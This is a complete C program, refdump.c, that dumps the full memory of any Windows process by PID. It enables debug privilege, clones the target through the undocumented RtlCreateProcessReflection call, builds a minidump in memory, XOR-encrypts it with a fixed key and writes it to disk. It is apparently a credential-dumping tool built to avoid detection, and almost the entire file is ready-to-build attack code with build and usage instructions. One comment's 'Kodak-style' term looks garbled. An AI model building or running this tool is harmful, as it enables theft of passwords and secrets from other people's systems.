/*
 * refdump.c - reflection-based suspended clone + in-memory minidump + XOR encryption
 *
 *   Usage:  refdump.exe <PID> [output_file]
 *           (output_file defaults to dump.bin)
 *
 *   Build (Visual Studio Developer Command Prompt):
 *           cl /O2 /W4 refdump.c /link dbghelp.lib
 *   or add refdump.c to a console project and add dbghelp.lib to Linker > Input.
 *
 *   Requires Windows 7 or newer (ntdll!RtlCreateProcessReflection).
 *
 *   What it does:
 *     1.  Opens the target process.
 *     2.  Calls ntdll!RtlCreateProcessReflection to create a suspended clone
 *         that shares the target's address space (a Kodak-style "reflection").
 *     3.  MiniDumpWriteDump (MiniDumpWithFullMemory) is run on the clone with
 *         I/O routed through callbacks, so the dump is built entirely in memory.
 *     4.  The dump buffer is XOR-encrypted and written to disk.
 *     Decrypt with the same XOR (key 0x41) applied to every byte.
 */

#include <windows.h>
#include <dbghelp.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#ifdef _MSC_VER
#pragma comment(lib, "dbghelp.lib")
#endif

/* mingw-w64's older dbghelp.h lacks the MINIDUMP_IO_CALLBACK members.
   The union layout is identical, so access it through the same offset. */
#if !defined(_MSC_VER)
typedef struct _MINIDUMP_IO_CALLBACK {
    HANDLE  Handle;
    ULONG64 Offset;
    PVOID   Buffer;
    ULONG   BufferBytes;
} MINIDUMP_IO_CALLBACK, *PMINIDUMP_IO_CALLBACK;
#define MDC_IO(input) ((PMINIDUMP_IO_CALLBACK)&(input)->Thread)
#else
#define MDC_IO(input) (&(input)->Io)
#endif

/* ---- ntdll!RtlCreateProcessReflection (undocumented, exported since Win7) ---- */

typedef struct _CLIENT_ID {
    HANDLE UniqueProcess;
    HANDLE UniqueThread;
} CLIENT_ID;

typedef struct _RTLP_PROCESS_REFLECTION_REFLECTION_INFORMATION {
    HANDLE ReflectionProcessHandle;
    HANDLE ReflectionThreadHandle;
    CLIENT_ID ReflectionClientId;
} RTLP_PROCESS_REFLECTION_REFLECTION_INFORMATION, *PRTLP_PROCESS_REFLECTION_REFLECTION_INFORMATION;

typedef LONG (NTAPI *TRtlCreateProcessReflection)(
    HANDLE ProcessHandle,
    ULONG Flags,
    PVOID StartRoutine,
    PVOID StartContext,
    HANDLE EventHandle,
    PRTLP_PROCESS_REFLECTION_REFLECTION_INFORMATION ReflectionInformation);

/* values from phnt (ntrtl.h) */
#define RTL_PROCESS_REFLECTION_FLAGS_NO_SYNCHRONIZE 0x00000008

#define XOR_KEY 0x41

/* ---- in-memory minidump buffer, filled by the MiniDumpWriteDump callback ---- */

typedef struct _MEM_DUMP {
    BYTE    *data;
    ULONG64  size;
    ULONG64  capacity;
} MEM_DUMP;

static BOOL memdump_reserve(MEM_DUMP *d, ULONG64 needed)
{
    ULONG64 newcap;
    BYTE *p;

    if (needed <= d->capacity)
        return TRUE;

    newcap = d->capacity ? d->capacity : (1ULL << 20); /* start at 1 MB */
    while (newcap < needed)
        newcap *= 2;

    p = (BYTE *)realloc(d->data, (size_t)newcap);
    if (!p)
        return FALSE;

    d->data = p;
    d->capacity = newcap;
    return TRUE;
}

static BOOL CALLBACK MinidumpCallback(
    PVOID param,
    const PMINIDUMP_CALLBACK_INPUT input,
    PMINIDUMP_CALLBACK_OUTPUT output)
{
    MEM_DUMP *d = (MEM_DUMP *)param;
    ULONG64 end;

    switch (input->CallbackType) {

    case IoStartCallback:
        /* take over all I/O (Status is the same bytes as ThreadWriteFlags) */
        output->ThreadWriteFlags = S_FALSE;
        break;

    case IoWriteAllCallback:
        {
            const PMINIDUMP_IO_CALLBACK io = MDC_IO(input);
            end = io->Offset + io->BufferBytes;
            if (!memdump_reserve(d, end))
                return FALSE;
            if (io->BufferBytes)
                memcpy(d->data + (size_t)io->Offset,
                       io->Buffer, io->BufferBytes);
            if (end > d->size)
                d->size = end;
            output->ThreadWriteFlags = S_OK;
        }
        break;

    case IoFinishCallback:
        output->ThreadWriteFlags = S_OK;
        break;

    case ReadMemoryFailureCallback:
        /* skip unreadable pages instead of failing the whole dump */
        output->ThreadWriteFlags = S_OK;
        break;

    case VmStartCallback:
        output->ThreadWriteFlags = S_OK; /* no virtual-memory callbacks needed */
        break;

    default:
        break;
    }

    return TRUE;
}

/* ---- helpers ---- */

static void enable_debug_privilege(void)
{
    HANDLE token;
    TOKEN_PRIVILEGES tp;
    LUID luid;

    if (!OpenProcessToken(GetCurrentProcess(),
                          TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &token))
        return;

    if (LookupPrivilegeValueA(NULL, "SeDebugPrivilege", &luid)) {
        tp.PrivilegeCount = 1;
        tp.Privileges[0].Luid = luid;
        tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
        AdjustTokenPrivileges(token, FALSE, &tp, 0, NULL, NULL);
    }

    CloseHandle(token);
}

static void xor_buffer(BYTE *buf, ULONG64 len)
{
    ULONG64 i;
    for (i = 0; i < len; i++)
        buf[i] ^= XOR_KEY;
}

static int usage(const char *argv0)
{
    printf("Usage: %s <PID> [output_file]\n", argv0);
    printf("  Creates a suspended reflection clone of <PID>,\n");
    printf("  dumps its memory to an in-memory minidump (full memory),\n");
    printf("  XOR-encrypts it (key 0x%02X) and writes it to disk.\n", XOR_KEY);
    printf("  Default output file: dump.bin\n");
    return 1;
}

/* ---- main ---- */

int main(int argc, char *argv[])
{
    DWORD pid = 0;
    const char *out_path = "dump.bin";
    char temp_path[MAX_PATH] = { 0 };
    char temp_file[MAX_PATH] = { 0 };

    HANDLE hTarget = NULL;
    HANDLE hClone = NULL;
    HANDLE hCloneThread = NULL;
    HANDLE hTempFile = NULL;

    TRtlCreateProcessReflection pRtlCreateProcessReflection;
    RTLP_PROCESS_REFLECTION_REFLECTION_INFORMATION refl = { 0 };

    MINIDUMP_CALLBACK_INFORMATION cbInfo;
    MEM_DUMP dump;
    FILE *f = NULL;

    LONG status;
    BOOL ok = FALSE;

    if (argc < 2)
        return usage(argv[0]);

    pid = (DWORD)strtoul(argv[1], NULL, 0);
    if (pid == 0)
        return usage(argv[0]);
    if (argc >= 3)
        out_path = argv[2];

    memset(&dump, 0, sizeof(dump));
    memset(&cbInfo, 0, sizeof(cbInfo));

    enable_debug_privilege();

    /* the parent (target) must accept an injected thread - rights per phnt docs */
    hTarget = OpenProcess(PROCESS_VM_OPERATION | PROCESS_CREATE_THREAD |
                          PROCESS_DUP_HANDLE, FALSE, pid);
    if (!hTarget) {
        fprintf(stderr, "[-] OpenProcess(%lu) failed: %lu\n", pid, GetLastError());
        return 1;
    }

    pRtlCreateProcessReflection = (TRtlCreateProcessReflection)(void *)GetProcAddress(
        GetModuleHandleA("ntdll.dll"), "RtlCreateProcessReflection");
    if (!pRtlCreateProcessReflection) {
        fprintf(stderr, "[-] RtlCreateProcessReflection not found (Windows 7+ required)\n");
        goto cleanup;
    }

    /* returns a clone that suspends itself - a frozen copy of the target's memory */
    status = pRtlCreateProcessReflection(hTarget,
                                         RTL_PROCESS_REFLECTION_FLAGS_NO_SYNCHRONIZE,
                                         NULL, NULL, NULL, &refl);
    if (status != 0) {
        fprintf(stderr, "[-] RtlCreateProcessReflection failed: 0x%08lX\n", status);
        goto cleanup;
    }

    hClone = refl.ReflectionProcessHandle;
    hCloneThread = refl.ReflectionThreadHandle;
    printf("[+] Reflected target %lu -> suspended clone %lu\n",
           pid, GetProcessId(hClone));

    /* DbgHelp still wants a writable handle; write to a throwaway temp file
       while all data is actually captured by the in-memory callback above */
    if (GetTempPathA(MAX_PATH, temp_path) &&
        GetTempFileNameA(temp_path, "rdf", 0, temp_file)) {
        hTempFile = CreateFileA(temp_file, GENERIC_WRITE, 0, NULL,
                                CREATE_ALWAYS, FILE_ATTRIBUTE_TEMPORARY, NULL);
    }
    if (!hTempFile)
        hTempFile = GetStdHandle(STD_OUTPUT_HANDLE);

    cbInfo.CallbackRoutine = MinidumpCallback;
    cbInfo.CallbackParam = &dump;

    if (!MiniDumpWriteDump(hClone, 0, hTempFile, MiniDumpWithFullMemory,
                           NULL, NULL, &cbInfo)) {
        fprintf(stderr, "[-] MiniDumpWriteDump failed: %lu\n", GetLastError());
        goto cleanup;
    }
    if (dump.size == 0) {
        fprintf(stderr, "[-] Minidump came back empty\n");
        goto cleanup;
    }

    printf("[+] In-memory minidump: %llu bytes\n", (unsigned long long)dump.size);

    xor_buffer(dump.data, dump.size);
    printf("[+] XOR-encrypted with key 0x%02X\n", XOR_KEY);

    f = fopen(out_path, "wb");
    if (!f) {
        fprintf(stderr, "[-] fopen('%s') failed: %lu\n", out_path, GetLastError());
        goto cleanup;
    }
    if (fwrite(dump.data, 1, (size_t)dump.size, f) != (size_t)dump.size) {
        fprintf(stderr, "[-] fwrite failed\n");
        fclose(f);
        f = NULL;
        goto cleanup;
    }
    fclose(f);
    f = NULL;

    printf("[+] Wrote %s (%llu bytes, XOR key 0x%02X)\n",
           out_path, (unsigned long long)dump.size, XOR_KEY);
    ok = TRUE;

cleanup:
    if (f)
        fclose(f);
    if (hTempFile && hTempFile != INVALID_HANDLE_VALUE &&
        hTempFile != GetStdHandle(STD_OUTPUT_HANDLE)) {
        CloseHandle(hTempFile);
        DeleteFileA(temp_file);
    }
    if (hCloneThread)
        CloseHandle(hCloneThread);
    if (hClone) {
        TerminateProcess(hClone, 0);
        CloseHandle(hClone);
    }
    if (hTarget)
        CloseHandle(hTarget);
    free(dump.data);

    return ok ? 0 : 1;
}
